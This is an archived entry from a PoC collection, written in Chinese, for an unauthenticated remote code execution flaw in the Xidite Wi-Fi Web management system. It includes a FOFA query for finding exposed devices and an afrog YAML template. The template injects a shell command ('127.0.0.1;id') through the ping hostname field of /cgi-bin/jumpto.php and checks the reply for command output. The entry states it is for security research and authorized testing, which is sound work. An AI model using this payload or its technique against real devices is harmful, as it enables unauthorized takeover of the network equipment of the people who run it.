---
title: 'xidite-wifi-web-cookie-bypass: 西迪特 Wi-Fi Web管理系统 未授权RCE漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 西迪特Wi-Fi Web管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xidite-wifi-web-cookie-bypass.yaml
biupoc_url: https://poc.biu.life/ti/TfIlz7ZUkfeu2IriMG0yy-G49oT3YfcKU9xpJS0XuBYFSF0a8JbM9mMfTNwXuFrW-aIpaKtQ6LMg9lkuzXyHD4Adv6rKL3hiKjVTnboDReAhLywlmF4leKlDlIpsQ_S-yi47OKFlhVc2X8Yv
references:
- http://wiki.timlzh.com/PeiQi-Wiki/wiki/iot/%E8%A5%BF%E8%BF%AA%E7%89%B9/%E8%A5%BF%E8%BF%AA%E7%89%B9%20Wi-Fi%20Web%E7%AE%A1%E7%90%86%20Cookie%20%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E/
- https://peiqi.wgpsec.org/wiki/iot/%E8%A5%BF%E8%BF%AA%E7%89%B9/%E8%A5%BF%E8%BF%AA%E7%89%B9%20Wi-Fi%20Web%E7%AE%A1%E7%90%86%20Cookie%20%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1700.html
- https://github.com/Threekiii/Awesome-POC
- https://github.com/1derian/pocsuite3_POC
---

# xidite-wifi-web-cookie-bypass: 西迪特 Wi-Fi Web管理系统 未授权RCE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TfIlz7ZUkfeu2IriMG0yy-G49oT3YfcKU9xpJS0XuBYFSF0a8JbM9mMfTNwXuFrW-aIpaKtQ6LMg9lkuzXyHD4Adv6rKL3hiKjVTnboDReAhLywlmF4leKlDlIpsQ_S-yi47OKFlhVc2X8Yv) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：西迪特Wi-Fi Web管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

西迪特提供的Wireless解决方案为客户提供一套云管理,可靠性高,覆盖范围广的无线组网产品。旨在解决用户网络覆盖信号范围小,信号低,网络不稳定,组网困难等问题。西迪特Wi-Fi Web管理系统存在未授权远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。fofa-query: title=="Wi-Fi Web管理"

## PoC

```yaml
id: xidite-wifi-web-cookie-bypass

info:
  name: 西迪特 Wi-Fi Web管理系统 未授权RCE漏洞
  author: daffainfo
  severity: critical
  verified: false
  description: |
    西迪特提供的Wireless解决方案为客户提供一套云管理,可靠性高,覆盖范围广的无线组网产品。旨在解决用户网络覆盖信号范围小,信号低,网络不稳定,组网困难等问题。西迪特Wi-Fi Web管理系统存在未授权远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa-query: title=="Wi-Fi Web管理"
  reference:
    - https://mp.weixin.qq.com/s/IIphedK_Npni5bJsQHfD0A

rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/jumpto.php?class=diagnosis&page=config_save&isphp=1
      body: "call_function=ping&iface=eth0&hostname=127.0.0.1%3Bid"
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_xidite-wifi-web-cookie-bypass-西迪特-wi-fi-web管理系统-未授权rce漏洞.yaml`](../../pocs/2025/2025_xidite-wifi-web-cookie-bypass-西迪特-wi-fi-web管理系统-未授权rce漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xidite-wifi-web-cookie-bypass.yaml
- http://wiki.timlzh.com/PeiQi-Wiki/wiki/iot/%E8%A5%BF%E8%BF%AA%E7%89%B9/%E8%A5%BF%E8%BF%AA%E7%89%B9%20Wi-Fi%20Web%E7%AE%A1%E7%90%86%20Cookie%20%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E/
- https://peiqi.wgpsec.org/wiki/iot/%E8%A5%BF%E8%BF%AA%E7%89%B9/%E8%A5%BF%E8%BF%AA%E7%89%B9%20Wi-Fi%20Web%E7%AE%A1%E7%90%86%20Cookie%20%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1700.html
- https://github.com/Threekiii/Awesome-POC
- https://github.com/1derian/pocsuite3_POC
